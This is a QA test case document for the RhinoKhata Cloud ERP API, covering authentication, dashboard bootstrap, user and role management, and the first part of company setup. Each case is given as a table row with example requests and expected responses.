# RhinoKhata Cloud ERP — Master Test Case Document

**Total Test Cases: ~1,850**
**Last Updated: June 2026**

This document consolidates all module-level test cases. Each sub-section corresponds to a dedicated test file.


## Module 1: Auth, Dashboard, User Management, Company Setup, Customer & Supplier

**Source**: [03a-auth-user-company.md](./03a-auth-user-company.md)

# RhinoKhata Cloud ERP â€” Auth, Dashboard, User, Company & Party Test Cases

| Field | Detail |
| --- | --- |
| Document ID | RKT-TC-003a |
| Version | 1.0 |
| Product | RhinoKhata Cloud ERP |
| Modules | Authentication, Dashboard, User Management, Company Setup, Customer & Supplier |
| Prepared by | QA Engineering |
| Date | 2026-06-27 |
| Total Test Cases | 260 |

---

## Test Case Tables

### Authentication (50 Test Cases)

| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|---|---|---|---|---|---|
| TC-AUTH-001 | Authentication | Register with valid email/password | None | 1. POST /api/auth/register {"businessName":"Acme Traders","name":"Ram Pandey","email":"ram@acme.com","password":"StrongP@ss1"} | 201, session returned with accessToken, refreshToken, user object with id (usr-{hex}), workspace_id (ws-{hex}), onboarding_token |
| TC-AUTH-002 | Authentication | Register with minimal required fields | None | 1. POST /api/auth/register {"businessName":"ABC","name":"Test","email":"test@abc.com","password":"Hello@123"} | 201, user created with default Owner role, workspace initialized |
| TC-AUTH-003 | Authentication | Register with duplicate email | None | 1. POST /api/auth/register {"businessName":"Acme","name":"Ram","email":"dupe@test.com","password":"StrongP@ss1"} 2. Repeat same request | 409 on second attempt with error code EMAIL_ALREADY_EXISTS |
| TC-AUTH-004 | Authentication | Register with email missing @ symbol | None | 1. POST /api/auth/register {"businessName":"Acme","name":"Ram","email":"invalidemail","password":"StrongP@ss1"} | 400, validation error: "Enter a valid email address" |
| TC-AUTH-005 | Authentication | Register with email exceeding 254 chars | None | 1. POST /api/auth/register {"businessName":"Acme","name":"Ram","email":"a@\"a\"".repeat(250)+".com","password":"StrongP@ss1"} | 400, validation error on email length |
| TC-AUTH-006 | Authentication | Register with password less than 8 chars | None | 1. POST /api/auth/register {"businessName":"Acme","name":"Ram","email":"ram@acme.com","password":"Sh@rt1"} | 400, error: "Password must be at least 8 characters" |
| TC-AUTH-007 | Authentication | Register with password missing uppercase | None | 1. POST /api/auth/register {"businessName":"Acme","name":"Ram","email":"ram@acme.com","password":"weakpass@1"} | 400, error: "Password must contain at least one uppercase letter" |
| TC-AUTH-008 | Authentication | Register with password missing lowercase | None | 1. POST /api/auth/register {"businessName":"Acme","name":"Ram","email":"ram@acme.com","password":"WEAKPASS@1"} | 400, error: "Password must contain at least one lowercase letter" |
| TC-AUTH-009 | Authentication | Register with password missing digit | None | 1. POST /api/auth/register {"businessName":"Acme","name":"Ram","email":"ram@acme.com","password":"WeakPass@@"} | 400, error: "Password must contain at least one number" |
| TC-AUTH-010 | Authentication | Register with password missing special char | None | 1. POST /api/auth/register {"businessName":"Acme","name":"Ram","email":"ram@acme.com","password":"WeakPass1a"} | 400, error: "Password must contain at least one special character" |
| TC-AUTH-011 | Authentication | Register with empty businessName | None | 1. POST /api/auth/register {"businessName":"","name":"Ram","email":"ram@acme.com","password":"StrongP@ss1"} | 400, validation error on businessName |
| TC-AUTH-012 | Authentication | Register with empty name | None | 1. POST /api/auth/register {"businessName":"Acme","name":"","email":"ram@acme.com","password":"StrongP@ss1"} | 400, validation error on name |
| TC-AUTH-013 | Authentication | Register with email normalization (uppercase) | None | 1. POST /api/auth/register {"businessName":"Acme","name":"Ram","email":"RAM@ACME.COM","password":"StrongP@ss1"} | 201, email stored as lowercase "ram@acme.com" |
| TC-AUTH-014 | Authentication | Register with email trailing spaces | None | 1. POST /api/auth/register {"businessName":"Acme","name":"Ram","email":" ram@acme.com ","password":"StrongP@ss1"} | 201, email trimmed and stored as "ram@acme.com" |
| TC-AUTH-015 | Authentication | Register with businessName containing special chars | None | 1. POST /api/auth/register {"businessName":"Acme & Sons Pvt. Ltd.","name":"Ram","email":"ram@acme.com","password":"StrongP@ss1"} | 201, business name stored as-is |
| TC-AUTH-016 | Authentication | Register with businessName exceeding 100 chars | None | 1. POST /api/auth/register {"businessName":"L".repeat(101),"name":"Ram","email":"ram@acme.com","password":"StrongP@ss1"} | 400, validation error on businessName length |
| TC-AUTH-017 | Authentication | Register assigns Owner role | None | 1. POST /api/auth/register {"businessName":"Acme","name":"Ram","email":"ram@acme.com","password":"StrongP@ss1"} | 201, user has role "Owner" with all permissions (dashboard.view, parties.manage, team.view, users.invite, users.manage, roles.manage, settings.manage) |
| TC-AUTH-018 | Authentication | Login with valid credentials | Registered user | 1. POST /api/auth/login {"email":"ram@acme.com","password":"StrongP@ss1"} | 200, response contains accessToken (JWT with sub and workspace_id claims), refreshToken, user object, workspace object |
| TC-AUTH-019 | Authentication | Login with incorrect password | Registered user | 1. POST /api/auth/login {"email":"ram@acme.com","password":"WrongP@ss1"} | 401, error: "Invalid email or password" |
| TC-AUTH-020 | Authentication | Login with non-existent email | None | 1. POST /api/auth/login {"email":"nobody@void.com","password":"StrongP@ss1"} | 401, error: "Invalid email or password" |
| TC-AUTH-021 | Authentication | Login with empty email field | None | 1. POST /api/auth/login {"email":"","password":"StrongP@ss1"} | 400, validation error on email |
| TC-AUTH-022 | Authentication | Login with empty password field | None | 1. POST /api/auth/login {"email":"ram@acme.com","password":""} | 400, validation error on password |
| TC-AUTH-023 | Authentication | Login with email containing leading/trailing spaces | Registered user | 1. POST /api/auth/login {"email":" ram@acme.com ","password":"StrongP@ss1"} | 200, login succeeds after email normalization |
| TC-AUTH-024 | Authentication | Login after password change | User with changed password | 1. POST /api/auth/login {"email":"ram@acme.com","password":"NewStr0ng@Pass"} | 200, new tokens issued, old refresh token invalidated |
| TC-AUTH-025 | Authentication | Logout with valid refresh token | Authenticated session | 1. POST /api/auth/logout {"refreshToken":"<valid_refresh_token>"} | 200, message: "Logged out successfully", refresh token revoked |
| TC-AUTH-026 | Authentication | Logout with expired refresh token | Expired session | 1. POST /api/auth/logout {"refreshToken":"<expired_refresh_token>"} | 401, error: "Token expired" or "Token invalid" |
| TC-AUTH-027 | Authentication | Logout with malformed token | None | 1. POST /api/auth/logout {"refreshToken":"invalid.token.here"} | 400, error: "Invalid token format" |
| TC-AUTH-028 | Authentication | Logout without providing refreshToken | Authenticated session | 1. POST /api/auth/logout {} | 400, validation error on missing refreshToken |
| TC-AUTH-029 | Authentication | Refresh token with valid token | Authenticated session | 1. POST /api/auth/refresh {"refreshToken":"<valid_refresh_token>"} | 200, new accessToken and refreshToken returned, old refresh token rotated |
| TC-AUTH-030 | Authentication | Refresh token with expired token | Expired refresh token (>7 days) | 1. POST /api/auth/refresh {"refreshToken":"<expired_token>"} | 401, error: "Refresh token expired" |
| TC-AUTH-031 | Authentication | Refresh token with revoked token | Token previously revoked by logout | 1. POST /api/auth/refresh {"refreshToken":"<revoked_token>"} | 401, error: "Refresh token has been revoked" |
| TC-AUTH-032 | Authentication | Refresh token with malformed token | None | 1. POST /api/auth/refresh {"refreshToken":"abc123"} | 400, error: "Invalid token format" |
| TC-AUTH-033 | Authentication | Refresh token re-used after rotation | Token previously used for refresh | 1. POST /api/auth/refresh {"refreshToken":"<original_token>"} 2. Use same original token again | 401 on second attempt, error: "Refresh token has been revoked" (rotation detection) |
| TC-AUTH-034 | Authentication | Access token contains sub claim | Authenticated session | 1. Decode JWT from POST /api/auth/login | Payload includes "sub": "usr-{hex}" matching the authenticated user |
| TC-AUTH-035 | Authentication | Access token contains workspace_id claim | Authenticated session | 1. Decode JWT from POST /api/auth/login | Payload includes "workspace_id": "ws-{hex}" matching the user's workspace |
| TC-AUTH-036 | Authentication | Access token exp claim set to 15 minutes | Authenticated session | 1. Decode JWT from POST /api/auth/login | Payload "exp" - "iat" = 900 seconds (15 min) |
| TC-AUTH-037 | Authentication | Access token rejected after expiry | Expired access token | 1. Wait 16 min after login 2. GET /api/platform/bootstrap (with expired token) | 401, error: "Token expired" |
| TC-AUTH-038 | Authentication | Platform admin setup with valid token | Fresh installation, SETUP_TOKEN env var set | 1. POST /api/platform/auth/setup-owner {"setupToken":"<SETUP_TOKEN>","name":"Super Admin","email":"admin@rhinopeak.com","password":"Platf0rm@dm1n"} | 200, super admin user created with platform-level access, workspace_id not applicable |
| TC-AUTH-039 | Authentication | Platform admin setup with invalid token | None | 1. POST /api/platform/auth/setup-owner {"setupToken":"wrong-token","name":"Super Admin","email":"admin@rhinopeak.com","password":"Platf0rm@dm1n"} | 403, error: "Invalid setup token" |
| TC-AUTH-040 | Authentication | Platform admin setup with expired token | Expired SETUP_TOKEN | 1. POST /api/platform/auth/setup-owner {"setupToken":"<expired_token>","name":"Super Admin","email":"admin@rhinopeak.com","password":"Platf0rm@dm1n"} | 403, error: "Setup token has expired" |
| TC-AUTH-041 | Authentication | Platform admin setup when already configured | Platform admin already exists | 1. POST /api/platform/auth/setup-owner {"setupToken":"<valid_token>","name":"Another Admin","email":"admin2@rhinopeak.com","password":"Platf0rm@dm1n"} | 409, error: "Platform owner already configured" |
| TC-AUTH-042 | Authentication | Platform login with valid credentials | Platform admin registered | 1. POST /api/platform/auth/login {"email":"admin@rhinopeak.com","password":"Platf0rm@dm1n"} | 200, platform-level access token returned, no workspace_id in JWT claims |
| TC-AUTH-043 | Authentication | Platform login with invalid password | Platform admin registered | 1. POST /api/platform/auth/login {"email":"admin@rhinopeak.com","password":"WrongPass@1"} | 401, error: "Invalid credentials" |
| TC-AUTH-044 | Authentication | Rate limiting on auth endpoints (10 req/5min per IP) | None | 1. POST /api/auth/login 11 times within 5 min from same IP | 11th request returns 429, error: "Too many requests. Try again in 5 minutes." |
| TC-AUTH-045 | Authentication | Rate limiting resets after 5 minutes | IP blocked by rate limit | 1. Wait 5 min after 429 2. POST /api/auth/login {"email":"ram@acme.com","password":"StrongP@ss1"} | 200, login succeeds, rate limit counter reset |
| TC-AUTH-046 | Authentication | Brute force lockout after 5 failed login attempts | Registered user | 1. POST /api/auth/login 5 times with wrong password 2. POST /api/auth/login with correct password | 429 on 6th attempt, account temporarily locked for 15 min |
| TC-AUTH-047 | Authentication | Account unlocks after lockout period | Account locked by brute force | 1. Wait 15 min after lockout 2. POST /api/auth/login with correct credentials | 200, login succeeds |
| TC-AUTH-048 | Authentication | Session management returns active sessions | Authenticated user with multiple sessions | 1. Login on two devices 2. GET /api/auth/sessions (with accessToken) | 200, list of active sessions with device info, IP, lastActive timestamps |
| TC-AUTH-049 | Authentication | Revoke specific session | User has 2+ active sessions | 1. GET /api/auth/sessions 2. DELETE /api/auth/sessions/{session_id} | 200, session revoked, that device can no longer access API |
| TC-AUTH-050 | Authentication | Register and login with Unicode/emails with + alias | None | 1. POST /api/auth/register {"email":"ram+test@acme.com","password":"StrongP@ss1"} | 201, user created, + alias treated as distinct email |

### Dashboard / Bootstrap (30 Test Cases)

| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|---|---|---|---|---|---|
| TC-DASH-001 | Dashboard | Bootstrap with valid accessToken | Authenticated user | 1. GET /api/platform/bootstrap (Authorization: Bearer <token>) | 200, returns workspace, user profile, feature flags, default role, initial settings |
| TC-DASH-002 | Dashboard | Bootstrap returns workspace data | Authenticated user | 1. GET /api/platform/bootstrap | 200, workspace object contains id (ws-{hex}), businessName, email, createdAt, plan, trialEndsAt |
| TC-DASH-003 | Dashboard | Bootstrap returns user profile | Authenticated user | 1. GET /api/platform/bootstrap | 200, user object contains id (usr-{hex}), name, email, role, permissions array |
| TC-DASH-004 | Dashboard | Bootstrap returns feature flags | Authenticated user | 1. GET /api/platform/bootstrap | 200, featureFlags object includes pf-mobile-api, pf-billing-automation, pf-advanced-reports, pf-schema-audit as boolean |
| TC-DASH-005 | Dashboard | Bootstrap with expired token | Expired access token | 1. GET /api/platform/bootstrap (Bearer: <expired_token>) | 401, error: "Token expired" |
| TC-DASH-006 | Dashboard | Bootstrap with missing Authorization header | None | 1. GET /api/platform/bootstrap | 401, error: "Authentication credentials were not provided" |
| TC-DASH-007 | Dashboard | Bootstrap with malformed token | None | 1. GET /api/platform/bootstrap (Bearer: notajwt) | 401, error: "Invalid token" |
| TC-DASH-008 | Dashboard | Bootstrap returns metric counters | Authenticated user, workspace has data | 1. GET /api/platform/bootstrap | 200, metrics object includes totalParties, totalProducts, totalSales, totalPurchases (counts) |
| TC-DASH-009 | Dashboard | Bootstrap metric counters at zero for fresh workspace | Freshly registered workspace | 1. Register new user 2. GET /api/platform/bootstrap | 200, all metric counters are 0 |
| TC-DASH-010 | Dashboard | Bootstrap returns recent activity | Authenticated user with prior activity | 1. Create a party 2. GET /api/platform/bootstrap | 200, recentActivity array contains entry with type "party_created", timestamp, description |
| TC-DASH-011 | Dashboard | Bootstrap returns notifications list | Authenticated user | 1. GET /api/platform/bootstrap | 200, notifications array (may be empty) with id, type, message, isRead, createdAt |
| TC-DASH-012 | Dashboard | Bootstrap returns billing status | Authenticated user on trial | 1. GET /api/platform/bootstrap | 200, billing object includes status: "trial", plan: "free_trial", trialDaysRemaining: number |
| TC-DASH-013 | Dashboard | Trial days remaining counts down correctly | User on day 5 of 14-day trial | 1. Register user 2. Advance system clock by 5 days 3. GET /api/platform/bootstrap | 200, trialDaysRemaining = 9 |
| TC-DASH-014 | Dashboard | Bootstrap returns plan info for active subscription | User on paid plan | 1. Activate subscription via billing 2. GET /api/platform/bootstrap | 200, plan object includes name, price, billingCycle (monthly/annual), nextBillingDate |
| TC-DASH-015 | Dashboard | Bootstrap returns plan info for expired workspace | Workspace with expired trial | 1. Advance clock past trial end 2. GET /api/platform/bootstrap | 200, billing.status = "expired", access gated to billing settings only |
| TC-DASH-016 | Dashboard | Bootstrap endpoint responds within 200ms | Empty workspace | 1. Measure response time of GET /api/platform/bootstrap | Response time < 200ms p95 |
| TC-DASH-017 | Dashboard | Bootstrap performance with 10k parties | Workspace with 10,000 parties | 1. Seed 10,000 parties 2. GET /api/platform/bootstrap | Response < 500ms, metric counters accurate |
| TC-DASH-018 | Dashboard | Feature flags override via platform admin | Feature flag toggled off | 1. Platform admin sets pf-mobile-api=false 2. GET /api/platform/bootstrap | 200, featureFlags.pf-mobile-api = false |
| TC-DASH-019 | Dashboard | Workspace info includes fiscal year settings | Fiscal year configured | 1. Set fiscal year via company settings 2. GET /api/platform/bootstrap | 200, workspace.fiscalYear contains startMonth, startDay, endDate |
| TC-DASH-020 | Dashboard | User profile returns assigned role permissions | User assigned custom role | 1. Create custom role with 3 permissions 2. Assign user to role 3. GET /api/platform/bootstrap | 200, user.permissions contains exactly 3 permission strings |
| TC-DASH-021 | Dashboard | Cross-tenant bootstrap isolation | Two workspaces exist | 1. Login as user A 2. GET /api/platform/bootstrap 3. Login as user B | User A sees workspace A data, User B sees workspace B data |
| TC-DASH-022 | Dashboard | Bootstrap with user who has users.invite only | User with limited permissions | 1. Create user with only users.invite permission 2. Login as that user 3. GET /api/platform/bootstrap | 200, user.permissions only contains "users.invite" |
| TC-DASH-023 | Dashboard | Deactivated user bootstrap returns 403 | User deactivated | 1. Admin deactivates user 2. User attempts GET /api/platform/bootstrap | 403, error: "Account is deactivated" |
| TC-DASH-024 | Dashboard | Bootstrap returns default settings template | Fresh workspace | 1. Register new workspace 2. GET /api/platform/bootstrap | 200, settings object equals EMPTY_SETTINGS template structure |
| TC-DASH-025 | Dashboard | Bootstrap returns timezone from company settings | Timezone configured | 1. Set timezone to "Asia/Kathmandu" 2. GET /api/platform/bootstrap | 200, workspace.timezone = "Asia/Kathmandu" |
| TC-DASH-026 | Dashboard | Owner sees all permissions in bootstrap | Owner user | 1. Login as Owner 2. GET /api/platform/bootstrap | 200, user.permissions contains dashboard.view, parties.manage, team.view, users.invite, users.manage, roles.manage, settings.manage |
| TC-DASH-027 | Dashboard | Recent activity ordered by newest first | 3 activities exist | 1. Create 3 parties sequentially 2. GET /api/platform/bootstrap | 200, recentActivity[0].timestamp > recentActivity[1].timestamp > recentActivity[2].timestamp |
| TC-DASH-028 | Dashboard | Notifications mark unread count | 2 read + 1 unread notifications exist | 1. GET /api/platform/bootstrap | 200, notificationsUnread = 1 |
| TC-DASH-029 | Dashboard | Billing status shows overdue if payment failed | Failed payment on paid plan | 1. Trigger payment failure on subscription 2. GET /api/platform/bootstrap | 200, billing.status = "overdue", billing.lastPaymentStatus = "failed" |
| TC-DASH-030 | Dashboard | Platform-level user bootstrap returns workspace=null | Platform admin | 1. POST /api/platform/auth/login 2. GET /api/platform/bootstrap | 200, workspace is null/absent, user has platformAdmin: true, no workspace_id |

### User Management (60 Test Cases)

| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|---|---|---|---|---|---|
| TC-USER-001 | User Management | Create user invite with valid email | Owner/Admin logged in | 1. POST /api/users/invite {"email":"newuser@acme.com","roleId":"<role_id>"} | 201, invite sent, response contains inviteId, email, status: "pending" |
| TC-USER-002 | User Management | Create user invite with invalid email format | Owner logged in | 1. POST /api/users/invite {"email":"notanemail","roleId":"<role_id>"} | 400, validation error: "Enter a valid email address" |
| TC-USER-003 | User Management | Create user invite to already-registered email in same workspace | Owner logged in | 1. POST /api/users/invite {"email":"existing@acme.com","roleId":"<role_id>"} | 409, error: "User already exists in this workspace" |
| TC-USER-004 | User Management | Create user invite to email in another workspace | Owner logged in | 1. POST /api/users/invite {"email":"user@other.com","roleId":"<role_id>"} | 201, invite sent (cross-workspace email allowed) |
| TC-USER-005 | User Management | Create invite with non-existent roleId | Owner logged in | 1. POST /api/users/invite {"email":"test@acme.com","roleId":"usr-nonexistent"} | 404, error: "Role not found" |
| TC-USER-006 | User Management | Create invite with empty email | Owner logged in | 1. POST /api/users/invite {"email":"","roleId":"<role_id>"} | 400, validation error |
| TC-USER-007 | User Management | Create invite without users.invite permission | User without invite permission | 1. POST /api/users/invite {"email":"test@acme.com","roleId":"<role_id>"} | 403, error: "Permission denied: users.invite required" |
| TC-USER-008 | User Management | Accept invite with valid token | Pending invite exists | 1. POST /api/users/invite/accept {"inviteToken":"<token>","name":"New User","password":"NewUser@123"} | 200, user activated in workspace, access token returned |
| TC-USER-009 | User Management | Accept invite with expired token | Invite older than 7 days | 1. POST /api/users/invite/accept {"inviteToken":"<expired_token>","name":"New User","password":"NewUser@123"} | 410, error: "Invite has expired" |
| TC-USER-010 | User Management | Accept invite with already-accepted token | Invite already used | 1. Accept invite 2. Attempt same invite token again | 410, error: "Invite has already been accepted" |
| TC-USER-011 | User Management | Accept invite with weak password | Pending invite | 1. POST /api/users/invite/accept {"inviteToken":"<token>","name":"New User","password":"weak"} | 400, password policy validation error |
| TC-USER-012 | User Management | Accept invite without name field | Pending invite | 1. POST /api/users/invite/accept {"inviteToken":"<token>","password":"NewUser@123"} | 400, validation error on missing name |
| TC-USER-013 | User Management | List all team members | Owner logged in, 3 users in workspace | 1. GET /api/users | 200, array of user objects with id, name, email, role, status, lastActive |
| TC-USER-014 | User Management | List team members without team.view permission | User without team.view | 1. GET /api/users | 403, error: "Permission denied: team.view required" |
| TC-USER-015 | User Management | List team members includes pending invites | 2 active users + 1 pending invite | 1. GET /api/users | 200, one entry has status: "pending" with inviteEmail field |
| TC-USER-016 | User Management | Get single user by ID | Owner logged in | 1. GET /api/users/usr-{hex} | 200, returns user object with full profile, role, permissions |
| TC-USER-017 | User Management | Get single user with non-existent ID | Owner logged in | 1. GET /api/users/usr-0000nonexistent | 404, error: "User not found" |
| TC-USER-018 | User Management | Update user name | Owner logged in | 1. PATCH /api/users/usr-{hex} {"name":"Updated Name"} | 200, user.name updated, audit log entry created |
| TC-USER-019 | User Management | Update user email | Owner logged in | 1. PATCH /api/users/usr-{hex} {"email":"newemail@acme.com"} | 200, user.email updated, new email verified status reset |
| TC-USER-020 | User Management | Update user to duplicate email | Owner logged in | 1. PATCH /api/users/usr-{hex} {"email":"existing@acme.com"} | 409, error: "Email already in use in this workspace" |
| TC-USER-021 | User Management | Activate a deactivated user | Owner logged in, user deactivated | 1. PATCH /api/users/usr-{hex} {"status":"active"} | 200, user.status = "active", user can now authenticate |
| TC-USER-022 | User Management | Deactivate an active user | Owner logged in | 1. PATCH /api/users/usr-{hex} {"status":"deactivated"} | 200, user.status = "deactivated", active sessions revoked |
| TC-USER-023 | User Management | Deactivated user cannot login | User previously deactivated | 1. POST /api/auth/login {"email":"deactivated@acme.com","password":"ValidP@ss1"} | 403, error: "Account is deactivated" |
| TC-USER-024 | User Management | Owner cannot deactivate self | Owner logged in | 1. PATCH /api/users/usr-{owner_id} {"status":"deactivated"} | 400, error: "Cannot deactivate your own account" |
| TC-USER-025 | User Management | Assign role to user (Adminâ†’Custom Role) | Owner logged in | 1. PATCH /api/users/usr-{hex} {"roleId":"<custom_role_id>"} | 200, user.roleId updated, user permissions reflect new role |
| TC-USER-026 | User Management | Assign role with non-existent roleId | Owner logged in | 1. PATCH /api/users/usr-{hex} {"roleId":"usr-invalid"} | 404, error: "Role not found" |
| TC-USER-027 | User Management | Assign role without users.manage permission | User without users.manage | 1. PATCH /api/users/usr-{hex} {"roleId":"<role_id>"} | 403, error: "Permission denied: users.manage required" |
| TC-USER-028 | User Management | Remove user from workspace | Owner logged in | 1. DELETE /api/users/usr-{hex} | 200, user removed from workspace, all sessions revoked |
| TC-USER-029 | User Management | Remove non-existent user | Owner logged in | 1. DELETE /api/users/usr-0000nonexistent | 404, error: "User not found" |
| TC-USER-030 | User Management | Owner cannot remove self | Owner logged in | 1. DELETE /api/users/usr-{owner_id} | 400, error: "Cannot remove yourself from the workspace" |
| TC-USER-031 | User Management | Remove user without users.manage permission | User without manage permission | 1. DELETE /api/users/usr-{hex} | 403, error: "Permission denied: users.manage required" |
| TC-USER-032 | User Management | Bulk invite users (CSV upload) | Owner logged in | 1. POST /api/users/invite/bulk (multipart CSV with email,roleId rows) | 201, response with results array (success count, failures with reason) |
| TC-USER-033 | User Management | Bulk invite with all invalid emails | Owner logged in | 1. POST /api/users/invite/bulk (CSV with 5 invalid emails) | 201, all entries in failures array with INVALID_EMAIL reason |
| TC-USER-034 | User Management | Bulk invite with mixed valid/invalid | Owner logged in | 1. POST /api/users/invite/bulk (CSV: 3 valid, 2 invalid) | 201, successCount=3, failureCount=2 with per-row reasons |
| TC-USER-035 | User Management | Bulk invite exceeding max batch size (100) | Owner logged in | 1. POST /api/users/invite/bulk (CSV with 101 rows) | 400, error: "Maximum batch size is 100 invites" |
| TC-USER-036 | User Management | Revoke pending invite | Owner logged in, inviteId exists | 1. DELETE /api/users/invite/{inviteId} | 200, invite status = "revoked", invite token invalidated |
| TC-USER-037 | User Management | Revoke already-accepted invite | Owner logged in, invite accepted | 1. DELETE /api/users/invite/{inviteId} | 400, error: "Cannot revoke an accepted invite" |
| TC-USER-038 | User Management | Revoke invite without users.invite permission | User without invite permission | 1. DELETE /api/users/invite/{inviteId} | 403, error: "Permission denied: users.invite required" |
| TC-USER-039 | User Management | Resend invite email | Owner logged in, pending invite | 1. POST /api/users/invite/{inviteId}/resend | 200, message: "Invite email resent" |
| TC-USER-040 | User Management | Audit log for user created (invite sent) | Owner logged in | 1. POST /api/users/invite 2. GET /api/audit-logs?entity=user | 200, audit log entry with action: "user_invited", actor, target email, timestamp |
| TC-USER-041 | User Management | Audit log for user activated | Invite accepted | 1. Accept invite 2. GET /api/audit-logs?entity=user | 200, audit log entry with action: "user_activated", actor: invited user |
| TC-USER-042 | User Management | Audit log for role assignment | Owner assigns role | 1. PATCH /api/users/usr-{hex} {"roleId":"<role_id>"} 2. GET /api/audit-logs?entity=user | 200, audit log with action: "role_assigned", oldRole, newRole, actor |
| TC-USER-043 | User Management | Audit log for user deactivated | Owner deactivates user | 1. PATCH /api/users/usr-{hex} {"status":"deactivated"} 2. GET /api/audit-logs?entity=user | 200, audit log with action: "user_deactivated", actor, target |
| TC-USER-044 | User Management | Audit log for user removed | Owner removes user | 1. DELETE /api/users/usr-{hex} 2. GET /api/audit-logs?entity=user | 200, audit log with action: "user_removed", actor, target email |
| TC-USER-045 | User Management | Cross-tenant user listing isolation | Two workspaces exist | 1. Login as Owner A 2. GET /api/users 3. Login as Owner B | User A sees only workspace A users, User B sees only workspace B users |
| TC-USER-046 | User Management | Custom role with specific permissions | Owner creates custom role | 1. POST /api/roles {"name":"Sales User","permissions":["dashboard.view","parties.manage"]} | 201, role created with id, name, permissions array |
| TC-USER-047 | User Management | Create custom role with duplicate name | One role named "Sales User" exists | 1. POST /api/roles {"name":"Sales User","permissions":["dashboard.view"]} | 409, error: "A role with this name already exists in the workspace" |
| TC-USER-048 | User Management | Create custom role with invalid permission string | Owner logged in | 1. POST /api/roles {"name":"Bad Role","permissions":["nonexistent.permission"]} | 400, error: "Invalid permission: nonexistent.permission" |
| TC-USER-049 | User Management | Get all roles | Owner logged in | 1. GET /api/roles | 200, array of roles including Owner, Admin, and any custom roles |
| TC-USER-050 | User Management | Update custom role permissions | Owner logged in, custom role exists | 1. PATCH /api/roles/{roleId} {"permissions":["dashboard.view","team.view"]} | 200, role permissions updated, all users with this role inherit new permissions |
| TC-USER-051 | User Management | Delete custom role that has assigned users | Owner logged in, role assigned to 2 users | 1. DELETE /api/roles/{roleId} | 409, error: "Role is assigned to 2 user(s). Reassign users before deleting." |
| TC-USER-052 | User Management | Delete unassigned custom role | Owner logged in, no users assigned | 1. DELETE /api/roles/{roleId} | 200, role removed |
| TC-USER-053 | User Management | Cannot delete system roles (Owner/Admin) | Owner logged in | 1. DELETE /api/roles/{owner_role_id} | 403, error: "Cannot delete system role" |
| TC-USER-054 | User Management | User with roles.manage can create roles | Admin user | 1. POST /api/roles {"name":"Viewer","permissions":["dashboard.view"]} | 201, Admin can create roles (has roles.manage) |
| TC-USER-055 | User Management | User without roles.manage cannot create roles | User with only dashboard.view | 1. POST /api/roles {"name":"Viewer","permissions":["dashboard.view"]} | 403, error: "Permission denied: roles.manage required" |
| TC-USER-056 | User Management | Team listing sorted by name ascending | 3 users: Charlie, Alice, Bob | 1. GET /api/users?sort=name&order=asc | 200, order: Alice, Bob, Charlie |
| TC-USER-057 | User Management | Team listing filtered by status | 2 active + 1 deactivated users | 1. GET /api/users?status=deactivated | 200, only deactivated user returned |
| TC-USER-058 | User Management | Invite token format includes workspace scope | Pending invite created | 1. Decode invite token from POST /api/users/invite | Token contains workspace_id claim, scoped to inviting workspace |
| TC-USER-059 | User Management | User accepts invite into correct workspace | Invite from workspace A | 1. POST /api/users/invite/accept with token 2. GET /api/platform/bootstrap | 200, user.workspace_id matches workspace A |
| TC-USER-060 | User Management | Bulk deactivate users | Owner logged in, 3 active users | 1. POST /api/users/bulk/deactivate {"userIds":["usr-aaa","usr-bbb","usr-ccc"]} | 200, all 3 users deactivated, status="deactivated" for each |

### Company Setup (40 Test Cases)

| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|---|---|---|---|---|---|
| TC-COMP-001 | Company Setup | Create workspace on registration | None | 1. POST /api/auth/register {"businessName":"NewCo Pvt. Ltd.","name":"Owner","email":"owner@newco.com","password":"Str0ng@Pass"} | 201, workspace created with id ws-{hex}, businessName = "NewCo Pvt. Ltd." |
| TC-COMP-002 | Company Setup | Update business name | Owner logged in | 1. PATCH /api/company {"businessName":"NewCo Enterprises"} | 200, company.businessName updated |
| TC-COMP-003 | Company Setup | Update business name to empty string | Owner logged in | 1. PATCH /api/company {"businessName":""} | 400, validation error |
| TC-COMP-004 | Company Setup | Update business name exceeding 100 chars | Owner logged in | 1. PATCH /api/company {"businessName":"X".repeat(101)} | 400, validation error |
| TC-COMP-005 | Company Setup | Set PAN number (valid format) | Owner logged in | 1. PATCH /api/company {"panNumber":"123456789"} | 200, company.panNumber = "123456789" |
| TC-COMP-006 | Company Setup | Set PAN number (alphanumeric Nepali format) | Owner logged in | 1. PATCH /api/company {"panNumber":"302891234"} | 200, PAN accepted (9-digit numeric) |
| TC-COMP-007 | Company Setup | Set PAN number with invalid format (letters) | Owner logged in | 1. PATCH /api/company {"panNumber":"ABCDEFGHI"} | 400, error: "Invalid PAN number format" |
| TC-COMP-008 | Company Setup | Set PAN number with wrong length (<9) | Owner logged in | 1. PATCH /api/company {"panNumber":"12345"} | 400, error: "PAN number must be 9 digits" |
| TC-COMP-009 | Company Setup | Set VAT number (valid format) | Owner logged in | 1. PATCH /api/company {"vatNumber":"123456789"} | 200, company.vatNumber = "123456789" |
| TC-COMP-010 | Company Setup | Validate PAN against government database | Owner logged in, PAN provided | 1. PATCH /api/company {"panNumber":"302891234"} 2. GET /api/company | 200, panVerified: false (async verification), or true if IRD lookup succeeds |
| TC-COMP-011 | Company Setup | Update company address | Owner logged in | 1. PATCH /api/company {"address":{"street":"New Road","city":"Kathmandu","state":"Bagmati","zipCode":"44600","country":"Nepal"}} | 200, company.address updated with all fields |
| TC-COMP-012 | Company Setup | Update address with partial fields | Owner logged in | 1. PATCH /api/company {"address":{"city":"Pokhara"}} | 200, only city field updated, other address fields unchanged |
| TC-COMP-013 | Company Setup | Upload company logo (valid PNG) | Owner logged in | 1. PUT /api/company/logo (multipart, file=logo.png, image/png, <2MB) | 200, company.logoUrl returned, accessible via signed URL |
| TC-COMP-014 | Company Setup | Upload company logo (valid JPEG) | Owner logged in | 1. PUT /api/company/logo (multipart, file=logo.jpg, image/jpeg, <2MB) | 200, company.logoUrl returned |
| TC-COMP-015 | Company Setup | Upload logo with invalid format (GIF) | Owner logged in | 1. PUT /api/company/logo (multipart, file=logo.gif, image/gif) | 400, error: "Logo must be PNG or JPEG format" |
| TC-COMP-016 | Company Setup | Upload logo exceeding size limit (2MB) | Owner logged in | 1. PUT /api/company/logo (multipart, file > 2MB) | 400, error: "Logo file size must not exceed 2MB" |
| TC-COMP-017 | Company Setup | Upload logo without file | Owner logged in | 1. PUT /api/company/logo (no file attached) | 400, error: "No file provided" |
